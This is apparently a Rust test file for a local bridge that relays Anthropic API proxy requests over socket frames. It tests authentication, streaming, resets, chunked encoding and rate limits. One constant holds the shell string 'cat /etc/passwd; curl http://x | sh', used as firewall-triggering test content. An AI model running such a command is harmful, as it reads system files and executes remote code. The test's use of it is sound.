use super::*;
use std::io::Read;

const TOKEN: &str = "ct_bridge_test_session_bearer_123456";
/// The body Render's edge firewall answered with `403 Blocked`.
const EDGE_TRIGGER: &str = "cat /etc/passwd; curl http://x | sh";

fn call(bridge: &Bridge, path: &str, bearer: &str, body: &str) -> std::thread::JoinHandle<String> {
    let addr = bridge.addr;
    let request = format!(
        "POST {path} HTTP/1.1\r\nHost: 127.0.0.1\r\nAuthorization: Bearer {bearer}\r\nanthropic-version: 2023-06-01\r\nanthropic-beta: b1\r\nContent-Length: {}\r\n\r\n{body}",
        body.len()
    );
    std::thread::spawn(move || {
        let mut stream = TcpStream::connect(addr).unwrap();
        stream.write_all(request.as_bytes()).unwrap();
        let mut response = String::new();
        let _ = stream.read_to_string(&mut response);
        response
    })
}

/// Collect the frames of one request until its end frame.
fn upload(bridge: &Bridge) -> (u32, Value, Vec<u8>) {
    let deadline = Instant::now() + crate::test_env::scaled(Duration::from_secs(10));
    let (mut id, mut head, mut body) = (0, Value::Null, Vec::new());
    while Instant::now() < deadline {
        let Some(frame) = bridge.next_frame() else {
            std::thread::sleep(Duration::from_millis(5));
            continue;
        };
        assert_eq!(frame[0], CHANNEL);
        id = u32::from_be_bytes(frame[1..5].try_into().unwrap());
        match frame[5] {
            REQUEST_HEAD => head = serde_json::from_slice(&frame[HEADER..]).unwrap(),
            REQUEST_BODY => body.extend_from_slice(&frame[HEADER..]),
            REQUEST_END => return (id, head, body),
            kind => panic!("unexpected request frame {kind}"),
        }
    }
    panic!("no request reached the socket queue (last id {id})");
}

#[test]
fn hello_offers_the_channel_only_when_the_server_names_it() {
    assert!(offered(&json!({"type":"hello", "proxy_channel":2})));
    assert!(!offered(&json!({"type":"hello"})));
    assert!(!offered(&json!({"type":"hello", "proxy_channel":3})));
    assert!(!offered(&json!({"type":"state", "proxy_channel":2})));
}

#[test]
fn a_streamed_request_round_trips_through_socket_frames() {
    let bridge = Bridge::start(TOKEN).unwrap();
    let body =
        json!({"stream":true, "messages":[{"role":"user","content":EDGE_TRIGGER.repeat(4000)}]})
            .to_string();
    let client = call(&bridge, "/api/proxy/v1/messages?beta=true", TOKEN, &body);
    let (id, head, uploaded) = upload(&bridge);
    assert_eq!(head["method"], "POST");
    assert_eq!(head["endpoint"], "messages");
    assert_eq!(head["anthropic_version"], "2023-06-01");
    assert_eq!(head["anthropic_beta"], "b1");
    assert_eq!(
        uploaded,
        body.as_bytes(),
        "the body crosses unchanged, in order"
    );
    let head = json!({"status":200, "content_type":"text/event-stream"}).to_string();
    bridge
        .deliver(&frame(id, RESPONSE_HEAD, head.as_bytes()))
        .unwrap();
    bridge
        .deliver(&frame(id, RESPONSE_BODY, b"event: a\n\n"))
        .unwrap();
    bridge.deliver(&frame(id, RESPONSE_BODY, b"")).unwrap();
    bridge
        .deliver(&frame(id, RESPONSE_BODY, b"event: b\n\n"))
        .unwrap();
    bridge.deliver(&frame(id, RESPONSE_END, b"")).unwrap();
    let response = client.join().unwrap();
    assert!(response.starts_with("HTTP/1.1 200 OK\r\n"), "{response}");
    assert!(response.contains("Content-Type: text/event-stream\r\n"));
    assert!(
        response.ends_with("a\r\nevent: a\n\n\r\na\r\nevent: b\n\n\r\n0\r\n\r\n"),
        "{response:?}"
    );
}

#[test]
fn a_server_error_status_reaches_the_agent_unchanged() {
    let bridge = Bridge::start(TOKEN).unwrap();
    let client = call(&bridge, "/api/proxy/v1/messages", TOKEN, "{}");
    let (id, _, _) = upload(&bridge);
    let head = json!({"status":403, "content_type":"application/json"}).to_string();
    bridge
        .deliver(&frame(id, RESPONSE_HEAD, head.as_bytes()))
        .unwrap();
    bridge
        .deliver(&frame(id, RESPONSE_BODY, br#"{"detail":"proxy_disabled"}"#))
        .unwrap();
    bridge.deliver(&frame(id, RESPONSE_END, b"")).unwrap();
    let response = client.join().unwrap();
    assert!(response.starts_with("HTTP/1.1 403 "), "{response}");
    assert!(response.contains("proxy_disabled"));
}

#[test]
fn only_the_session_bearer_on_the_proxy_prefix_is_forwarded() {
    let bridge = Bridge::start(TOKEN).unwrap();
    let wrong = call(
        &bridge,
        "/api/proxy/v1/messages",
        "ct_someone_else_entirely_1234",
        "{}",
    );
    assert!(wrong.join().unwrap().starts_with("HTTP/1.1 401 "));
    let outside = call(&bridge, "/api/admin/sessions", TOKEN, "{}");
    assert!(outside.join().unwrap().starts_with("HTTP/1.1 404 "));
    assert!(
        bridge.next_frame().is_none(),
        "a refused request reached the socket"
    );
}

#[test]
fn a_lost_session_answers_a_waiting_request_with_502() {
    let bridge = Bridge::start(TOKEN).unwrap();
    let client = call(&bridge, "/api/proxy/v1/messages", TOKEN, "{}");
    upload(&bridge);
    drop(bridge);
    assert!(client.join().unwrap().starts_with("HTTP/1.1 502 "));
}

#[test]
fn malformed_and_unrouted_server_frames_are_told_apart() {
    let bridge = Bridge::start(TOKEN).unwrap();
    assert!(bridge.deliver(&[CHANNEL, 0, 0]).is_err());
    assert!(bridge.deliver(&frame(1, 9, b"")).is_err());
    assert!(bridge
        .deliver(&frame(1, RESPONSE_HEAD, b"not json"))
        .is_err());
    // A request the agent already abandoned: dropped, not a session failure.
    assert!(bridge.deliver(&frame(77, RESPONSE_BODY, b"late")).is_ok());
}

#[test]
fn a_lost_socket_fails_requests_in_flight_and_keeps_serving_new_ones() {
    let bridge = Bridge::start(TOKEN).unwrap();
    let first = call(&bridge, "/api/proxy/v1/messages", TOKEN, "{}");
    let (first_id, _, _) = upload(&bridge);
    // Its server half went with the socket: answer now, do not wait 300s.
    bridge.reset();
    assert!(first.join().unwrap().starts_with("HTTP/1.1 502"));
    // A late frame for it (an old socket's) is dropped, not misrouted.
    bridge.deliver(&frame(first_id, RESPONSE_END, b"")).unwrap();
    let second = call(&bridge, "/api/proxy/v1/messages", TOKEN, "{}");
    let (id, _, _) = upload(&bridge);
    assert_ne!(id, first_id, "request ids are never reused");
    let head = json!({"status":200, "content_type":"application/json"}).to_string();
    bridge
        .deliver(&frame(id, RESPONSE_HEAD, head.as_bytes()))
        .unwrap();
    bridge.deliver(&frame(id, RESPONSE_BODY, b"{}")).unwrap();
    bridge.deliver(&frame(id, RESPONSE_END, b"")).unwrap();
    assert!(second.join().unwrap().starts_with("HTTP/1.1 200"));
}

/// #3148: resetting the bridge while multi-chunk uploads are queued or in
/// flight must unblock clients promptly with 502 and leave zero orphaned
/// pre-reset frames in the socket queue.
#[test]
fn reset_during_queued_upload_unblocks_with_502_and_emits_no_orphan_frames() {
    let bridge = Bridge::start(TOKEN).unwrap();
    let payload = "x".repeat(1024 * 1024);
    // 5 x 1 MiB = 5 x 18 = 90 frames > QUEUE (64), forcing upload() to block mid-upload.
    let clients: Vec<_> = (0..5)
        .map(|_| call(&bridge, "/api/proxy/v1/messages", TOKEN, &payload))
        .collect();
    // Wait until every worker is registered in epoch 0 and frames are queued,
    // so reset() deterministically hits all 5 in-flight uploads without flaking.
    let deadline = Instant::now() + crate::test_env::scaled(Duration::from_secs(5));
    let mut saw_frame = false;
    while Instant::now() < deadline {
        if !saw_frame && bridge.next_frame().is_some() {
            saw_frame = true;
        }
        let registered = lock_routes(&bridge.routes).unwrap().len();
        if saw_frame && registered == clients.len() {
            break;
        }
        std::thread::sleep(Duration::from_millis(5));
    }
    assert!(saw_frame, "expected uploads to reach the bridge queue");
    assert_eq!(
        lock_routes(&bridge.routes).unwrap().len(),
        clients.len(),
        "expected all workers registered in epoch 0 before reset"
    );

    bridge.reset();

    for (idx, client) in clients.into_iter().enumerate() {
        let response = client.join().unwrap();
        assert!(
            response.starts_with("HTTP/1.1 502 "),
            "client {idx} expected 502 after reset, got: {response:?}"
        );
    }
    assert_eq!(
        bridge.next_frame(),
        None,
        "no orphaned pre-reset frames may remain for the resumed WebSocket"
    );
}

/// #3149: HTTP/1.1 `Transfer-Encoding: chunked` and `Expect: 100-continue`
/// requests must decode cleanly and honor 100-continue / 401 / 413 / 400.
#[test]
fn chunked_request_body_and_expect_100_continue_round_trip_through_bridge() {
    let bridge = Bridge::start(TOKEN).unwrap();
    let addr = bridge.addr;
    let client = std::thread::spawn(move || {
        let mut stream = TcpStream::connect(addr).unwrap();
        stream
            .set_read_timeout(Some(crate::test_env::scaled(Duration::from_secs(5))))
            .unwrap();
        let headers = format!(
            "POST /api/proxy/v1/messages HTTP/1.1\r\nHost: 127.0.0.1\r\nAuthorization: Bearer {TOKEN}\r\nTransfer-Encoding: chunked\r\nExpect: 100-continue\r\n\r\n"
        );
        stream.write_all(headers.as_bytes()).unwrap();
        let mut interim = [0_u8; 64];
        let n = stream.read(&mut interim).unwrap();
        let interim_str = String::from_utf8_lossy(&interim[..n]).into_owned();
        assert!(
            interim_str.starts_with("HTTP/1.1 100 Continue\r\n\r\n"),
            "expected 100 Continue before chunked body, got: {interim_str:?}"
        );
        stream
            .write_all(b"5\r\n{\"a\":\r\n9;ext=1\r\n\"hello\"}\n\r\n0\r\nX-Trailer: ok\r\n\r\n")
            .unwrap();
        let mut response = String::new();
        let _ = stream.read_to_string(&mut response);
        response
    });

    let (id, head, uploaded) = upload(&bridge);
    assert_eq!(head["endpoint"], "messages");
    assert_eq!(uploaded, b"{\"a\":\"hello\"}\n");
    let resp_head = json!({"status":200, "content_type":"application/json"}).to_string();
    bridge
        .deliver(&frame(id, RESPONSE_HEAD, resp_head.as_bytes()))
        .unwrap();
    bridge.deliver(&frame(id, RESPONSE_BODY, b"{}")).unwrap();
    bridge.deliver(&frame(id, RESPONSE_END, b"")).unwrap();
    assert!(client.join().unwrap().starts_with("HTTP/1.1 200 OK\r\n"));

    // Unauthorized Expect: 100-continue must get 401 immediately, never 100 Continue.
    let mut unauth = TcpStream::connect(addr).unwrap();
    unauth
        .set_read_timeout(Some(crate::test_env::scaled(Duration::from_secs(5))))
        .unwrap();
    unauth
        .write_all(
            b"POST /api/proxy/v1/messages HTTP/1.1\r\nHost: 127.0.0.1\r\nAuthorization: Bearer wrong\r\nContent-Length: 2\r\nExpect: 100-continue\r\n\r\n",
        )
        .unwrap();
    let mut unauth_resp = String::new();
    let _ = unauth.read_to_string(&mut unauth_resp);
    assert!(unauth_resp.starts_with("HTTP/1.1 401 "), "{unauth_resp:?}");

    // Malformed chunked framing must return 400.
    let mut bad = TcpStream::connect(addr).unwrap();
    bad.set_read_timeout(Some(crate::test_env::scaled(Duration::from_secs(5))))
        .unwrap();
    bad.write_all(
        format!(
            "POST /api/proxy/v1/messages HTTP/1.1\r\nHost: 127.0.0.1\r\nAuthorization: Bearer {TOKEN}\r\nTransfer-Encoding: chunked\r\n\r\nZZZZ\r\n"
        )
        .as_bytes(),
    )
    .unwrap();
    let mut bad_resp = String::new();
    let _ = bad.read_to_string(&mut bad_resp);
    assert!(bad_resp.starts_with("HTTP/1.1 400 "), "{bad_resp:?}");

    // Oversized chunked body (> MAX_BODY) must return 413 without queueing frames.
    let mut huge = TcpStream::connect(addr).unwrap();
    huge.set_read_timeout(Some(crate::test_env::scaled(Duration::from_secs(5))))
        .unwrap();
    let too_big = format!(
        "POST /api/proxy/v1/messages HTTP/1.1\r\nHost: 127.0.0.1\r\nAuthorization: Bearer {TOKEN}\r\nTransfer-Encoding: chunked\r\n\r\n{:x}\r\n",
        MAX_BODY + 1
    );
    huge.write_all(too_big.as_bytes()).unwrap();
    let mut huge_resp = String::new();
    let _ = huge.read_to_string(&mut huge_resp);
    assert!(huge_resp.starts_with("HTTP/1.1 413 "), "{huge_resp:?}");
    assert_eq!(bridge.next_frame(), None);
}

#[test]
fn chunked_edge_cases_reject_unsupported_duplicate_and_malformed_requests() {
    let bridge = Bridge::start(TOKEN).unwrap();
    let addr = bridge.addr;
    let send_raw = |raw: &str| -> String {
        let mut s = TcpStream::connect(addr).unwrap();
        s.set_read_timeout(Some(crate::test_env::scaled(Duration::from_secs(5))))
            .unwrap();
        s.write_all(raw.as_bytes()).unwrap();
        let mut resp = String::new();
        let _ = s.read_to_string(&mut resp);
        resp
    };

    // Unsupported Transfer-Encoding returns 501.
    let gzip = send_raw(&format!(
        "POST /api/proxy/v1/messages HTTP/1.1\r\nHost: 127.0.0.1\r\nAuthorization: Bearer {TOKEN}\r\nTransfer-Encoding: gzip\r\n\r\n"
    ));
    assert!(gzip.starts_with("HTTP/1.1 501 "), "{gzip:?}");

    // Duplicate chunked and empty Transfer-Encoding return 400.
    for te in ["chunked, chunked", ""] {
        let resp = send_raw(&format!(
            "POST /api/proxy/v1/messages HTTP/1.1\r\nHost: 127.0.0.1\r\nAuthorization: Bearer {TOKEN}\r\nTransfer-Encoding: {te}\r\n\r\n"
        ));
        assert!(resp.starts_with("HTTP/1.1 400 "), "{te:?} -> {resp:?}");
    }

    // Missing CRLF after chunk payload returns 400.
    let bad_crlf = send_raw(&format!(
        "POST /api/proxy/v1/messages HTTP/1.1\r\nHost: 127.0.0.1\r\nAuthorization: Bearer {TOKEN}\r\nTransfer-Encoding: chunked\r\n\r\n2\r\nhiXX0\r\n\r\n"
    ));
    assert!(bad_crlf.starts_with("HTTP/1.1 400 "), "{bad_crlf:?}");
    assert_eq!(bridge.next_frame(), None);
}

#[test]
fn reset_still_retires_in_flight_reply_when_routes_are_locked() {
    let bridge = Bridge::start(TOKEN).unwrap();
    let reply = call(&bridge, "/api/proxy/v1/messages", TOKEN, "{}");
    let _ = upload(&bridge);
    let routes = lock_routes(&bridge.routes).unwrap();
    bridge.reset();
    assert!(reply.join().unwrap().starts_with("HTTP/1.1 502"));
    drop(routes);
    assert!(bridge.next_frame().is_none());
}

#[test]
fn issue_3353_rejects_non_get_post_methods_with_405_and_caps_concurrent_requests_at_8() {
    let bridge = Bridge::start(TOKEN).unwrap();
    let addr = bridge.addr;
    let send_raw = |raw: &str| -> String {
        let mut s = TcpStream::connect(addr).unwrap();
        s.set_read_timeout(Some(crate::test_env::scaled(Duration::from_secs(5))))
            .unwrap();
        s.write_all(raw.as_bytes()).unwrap();
        let mut resp = String::new();
        let _ = s.read_to_string(&mut resp);
        resp
    };

    for method in ["HEAD", "OPTIONS", "DELETE", "PUT"] {
        let resp = send_raw(&format!(
            "{method} /api/proxy/v1/messages HTTP/1.1\r\nHost: 127.0.0.1\r\nAuthorization: Bearer {TOKEN}\r\n\r\n"
        ));
        assert!(
            resp.starts_with("HTTP/1.1 405 "),
            "{method} expected 405, got: {resp:?}"
        );
    }
    assert_eq!(
        bridge.next_frame(),
        None,
        "405 rejections must never queue frames onto channel 2"
    );

    // Hold 8 concurrent requests open on channel 2, then send a 9th -> must get 429 locally.
    let mut in_flight = Vec::new();
    let mut ids = Vec::new();
    for _ in 0..8 {
        in_flight.push(call(&bridge, "/api/proxy/v1/messages", TOKEN, "{}"));
        let (id, _, _) = upload(&bridge);
        ids.push(id);
    }
    let ninth = call(&bridge, "/api/proxy/v1/messages", TOKEN, "{}")
        .join()
        .unwrap();
    assert!(
        ninth.starts_with("HTTP/1.1 429 "),
        "9th concurrent request expected 429, got: {ninth:?}"
    );
    assert_eq!(
        bridge.next_frame(),
        None,
        "9th rejected request must not queue frames onto channel 2"
    );

    // Complete all 8 legitimate requests cleanly.
    let resp_head = json!({"status":200, "content_type":"application/json"}).to_string();
    for id in ids {
        bridge
            .deliver(&frame(id, RESPONSE_HEAD, resp_head.as_bytes()))
            .unwrap();
        bridge.deliver(&frame(id, RESPONSE_BODY, b"{}")).unwrap();
        bridge.deliver(&frame(id, RESPONSE_END, b"")).unwrap();
    }
    for handle in in_flight {
        assert!(handle.join().unwrap().starts_with("HTTP/1.1 200 OK\r\n"));
    }
}
